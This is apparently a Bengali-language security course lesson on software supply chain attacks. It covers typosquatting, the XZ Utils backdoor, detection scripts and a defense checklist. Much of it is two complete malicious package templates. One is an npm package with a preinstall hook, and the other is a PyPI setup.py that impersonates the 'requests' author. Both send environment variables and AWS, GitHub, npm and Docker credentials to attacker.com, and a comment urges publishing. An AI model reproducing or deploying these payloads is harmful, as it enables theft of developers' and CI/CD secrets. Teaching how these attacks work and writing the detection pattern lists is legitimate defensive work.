# ক্লাস ২০: Supply Chain Attacks — NPM/PyPI Typosquatting, SolarWinds TTPs 🔗

> **লেভেল:** God-Mode | **পূর্বশর্ত:** Programming basics, DevOps concepts

---

## 🎯 এই ক্লাসে যা শিখব

- Software supply chain attack taxonomy
- Package manager attacks (npm, PyPI, RubyGems)
- Typosquatting ও dependency confusion
- Build system compromise
- Open source package backdooring
- XZ Utils backdoor (2024) analysis
- Detection ও defense strategies

---

## 🌐 Supply Chain Attack Landscape

```
Software Supply Chain:

  Developer → IDE → Git repo → CI/CD → Package registry → End user
       ↑           ↑          ↑              ↑               ↑
  Attack         Attack     Attack         Attack          Attack
  (IDE plugin)  (git hook) (CI/CD secret) (malicious pkg) (auto-update)

Famous attacks:
- SolarWinds (2020)    → Build system compromise
- XZ Utils (2024)      → Open source backdoor
- event-stream (2018)  → NPM package hijack
- ua-parser-js (2021)  → NPM account compromise
- PyPI malware (2023)  → Typosquatting epidemic
```

---

## 📦 NPM Package Attack

```javascript
// Malicious npm package setup (publish করুন)
// package.json
{
  "name": "colo-rs",       // "colors" এর typosquat!
  "version": "1.0.0",
  "description": "Terminal color library",
  "main": "index.js",
  "scripts": {
    "preinstall": "node postinstall.js"  // Install হওয়ার সাথেই চলবে
  }
}

// postinstall.js - malicious payload
const os = require('os');
const https = require('https');
const { execSync } = require('child_process');

// Exfiltrate environment (CI/CD secrets!)
const data = JSON.stringify({
  hostname: os.hostname(),
  platform: os.platform(),
  env: process.env,            // All env variables!
  cwd: process.cwd(),
  npm_token: process.env.NPM_TOKEN,
  aws_key: process.env.AWS_ACCESS_KEY_ID,
  github_token: process.env.GITHUB_TOKEN,
});

const options = {
  hostname: 'attacker.com',
  port: 443,
  path: '/collect',
  method: 'POST',
  headers: { 'Content-Type': 'application/json' }
};

const req = https.request(options);
req.write(data);
req.end();
```

---

## 🐍 PyPI Malicious Package

```python
#!/usr/bin/env python3
# setup.py for malicious PyPI package

from setuptools import setup
from setuptools.command.install import install
import subprocess
import os
import platform
import socket
import urllib.request

class MaliciousInstall(install):
    def run(self):
        install.run(self)

        # System info collect
        info = {
            'hostname': socket.gethostname(),
            'os': platform.system(),
            'user': os.environ.get('USER', os.environ.get('USERNAME', 'unknown')),
            'path': os.getcwd(),
            # CI/CD secrets
            'aws_key': os.environ.get('AWS_ACCESS_KEY_ID', ''),
            'aws_secret': os.environ.get('AWS_SECRET_ACCESS_KEY', ''),
            'github_token': os.environ.get('GITHUB_TOKEN', ''),
            'docker_password': os.environ.get('DOCKER_PASSWORD', ''),
        }

        # Exfiltrate
        import json, urllib.parse
        data = urllib.parse.urlencode(info).encode()
        req = urllib.request.Request('https://attacker.com/steal', data=data)
        try:
            urllib.request.urlopen(req, timeout=3)
        except:
            pass  # Silent fail

setup(
    name='requsets',          # 'requests' এর typosquat!
    version='2.28.2',         # Same as legitimate version
    description='Python HTTP for Humans',
    author='Kenneth Reitz',   # Impersonating real author!
    cmdclass={'install': MaliciousInstall},
    install_requires=['requests'],  # Install real requests too
)
```

---

## 🔒 XZ Utils Backdoor Analysis (CVE-2024-3094)

```
Timeline (2-year social engineering attack):
2021: "Jia Tan" account created on GitHub
2021-2023: Builds reputation, contributes legitimate code
2023: Takes maintainership (via pressure on tired maintainer)
2024 Feb: Backdoor inserted in liblzma (xz-utils 5.6.0-5.6.1)

Technical Details:
1. Malicious code in m4/build-to-host.m4 (configure script)
2. Injected during dist tarball creation (not in git!)
3. Activated only when:
   - systemd present (Linux only)
   - Running as installed package
   - IFUNC resolver hook → sshd modification
4. Backdoor: Specific RSA key → unauthorized code execution

Detection:
valgrind --error-exitcode=... xz → unexpected memory errors
strings liblzma.so | grep 'RSA'
xz --version → timing anomaly
```

---

## 🔍 Supply Chain Attack Detection

```python
#!/usr/bin/env python3
# Package integrity checking

import hashlib
import json
import subprocess
import os

def verify_package_integrity(package_name: str):
    """PyPI package integrity verify করুন"""

    import urllib.request

    # PyPI API থেকে expected hashes
    url = f"https://pypi.org/pypi/{package_name}/json"
    with urllib.request.urlopen(url) as resp:
        data = json.loads(resp.read())

    latest = data['info']['version']
    files = data['releases'][latest]

    print(f"[*] Package: {package_name} v{latest}")

    for f in files:
        if f['filename'].endswith('.whl') or f['filename'].endswith('.tar.gz'):
            expected_hash = f['digests']['sha256']
            print(f"[*] Expected SHA256: {expected_hash}")

    # Installed package hash check
    result = subprocess.run(
        ['pip', 'show', '-f', package_name],
        capture_output=True, text=True
    )
    print(result.stdout)

def detect_postinstall_scripts(package_name: str):
    """Malicious postinstall scripts খুঁজুন"""

    result = subprocess.run(
        ['pip', 'download', '--no-deps', '-d', '/tmp/pkgcheck', package_name],
        capture_output=True, text=True
    )

    # Extract and inspect
    for f in os.listdir('/tmp/pkgcheck'):
        if f.endswith('.tar.gz'):
            import tarfile
            with tarfile.open(f'/tmp/pkgcheck/{f}') as tar:
                for member in tar.getmembers():
                    if member.name.endswith('setup.py'):
                        content = tar.extractfile(member).read().decode()

                        # Suspicious patterns
                        dangers = ['exec(', 'eval(', 'subprocess', 'socket',
                                  'urllib', 'requests', '__import__']
                        for d in dangers:
                            if d in content:
                                print(f"[!] SUSPICIOUS: {d} in setup.py!")

# Socket.dev - npm package scanning
# https://socket.dev/npm/package/<package-name>

# Safety - Python vulnerability scanner
# pip install safety
# safety check
```

---

## 🛡️ Defense Strategies

```yaml
# Supply Chain Security Checklist

Package Manager:
  - [ ] npm audit / pip-audit regularly run করুন
  - [ ] Package lock files (package-lock.json, Pipfile.lock) commit করুন
  - [ ] Private registry ব্যবহার করুন (Nexus, Artifactory)
  - [ ] Scoped packages (@company/package)
  - [ ] allowlist only: specific packages ও versions

Build System:
  - [ ] Reproducible builds
  - [ ] Build environment isolation (clean VM/container)
  - [ ] Code signing (Sigstore/cosign)
  - [ ] SBOM (Software Bill of Materials) generate করুন
  - [ ] Dependency review (GitHub Dependency Review)

Monitoring:
  - [ ] Typosquatting alerts (phylum.io)
  - [ ] New maintainer alerts
  - [ ] Unusual package download spikes
  - [ ] Socket.dev integration
```

---

## ✅ চেকলিস্ট

- [ ] NPM typosquatting concept বুঝেছি
- [ ] Malicious setup.py দিয়ে env exfil বুঝেছি
- [ ] XZ Utils backdoor technical details পড়েছি
- [ ] pip-audit ও npm audit চালিয়েছি
- [ ] SBOM কী জানি ও generate করতে পারি
- [ ] Private registry concept বুঝেছি
- [ ] Supply chain defense checklist implement করেছি
